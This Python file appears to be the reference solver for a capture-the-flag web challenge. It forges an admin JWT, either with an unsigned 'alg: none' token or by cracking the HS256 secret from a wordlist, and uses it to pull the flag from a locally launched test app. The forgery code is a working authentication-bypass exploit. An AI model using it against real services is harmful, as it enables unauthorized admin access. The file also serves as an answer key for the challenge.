from __future__ import annotations

import base64
import json
import os
import socket
import subprocess
import sys
import time
from pathlib import Path
from typing import Any

import jwt
import requests


def _free_port() -> int:
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


def _b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _http() -> requests.Session:
    s = requests.Session()
    s.trust_env = False
    return s


def _solve_url(base_url: str, design: dict[str, Any]) -> tuple[str, list[str]]:
    http = _http()
    guest_tok = http.get(f"{base_url}/token", timeout=5).json()["token"]
    opt = design["structural_option"]

    if opt == "alg_none":
        hdr = _b64u(json.dumps({"alg": "none", "typ": "JWT"}).encode())
        pld = _b64u(json.dumps({"sub": "guest", "role": "admin"}).encode())
        forged = f"{hdr}.{pld}."
    else:
        cracked = None
        for cand in design["jwt"]["wordlist"]:
            try:
                jwt.decode(guest_tok, cand, algorithms=["HS256"])
                cracked = cand
                break
            except Exception:
                continue
        if not cracked:
            raise AssertionError("Could not recover JWT secret from wordlist")
        forged = jwt.encode({"sub": "guest", "role": "admin"}, cracked, algorithm="HS256")

    resp = http.get(f"{base_url}/admin", headers={"Authorization": f"Bearer {forged}"}, timeout=5)
    if resp.status_code != 200:
        raise AssertionError(f"Admin access failed: {resp.status_code} {resp.text}")
    return resp.json()["flag"], ["fetch guest JWT from /token", f"forge admin JWT ({opt})", "request /admin"]


def solve(target: Any, design: dict[str, Any], test_flag: str = "CTF{0123456789abcdef01234567}") -> tuple[str, list[str]]:
    if isinstance(target, str) and target.startswith("http"):
        return _solve_url(target.rstrip("/"), design)

    app_dir = Path(target)
    port = _free_port()
    env = dict(os.environ, FLAG=test_flag, PORT=str(port))
    proc = subprocess.Popen(
        [sys.executable, str(app_dir / "app.py")],
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    base = f"http://127.0.0.1:{port}"
    http = _http()
    try:
        for _ in range(40):
            try:
                if http.get(f"{base}/healthz", timeout=0.5).status_code == 200:
                    break
            except Exception:
                time.sleep(0.1)
        return _solve_url(base, design)
    finally:
        proc.terminate()
        proc.wait(timeout=5)
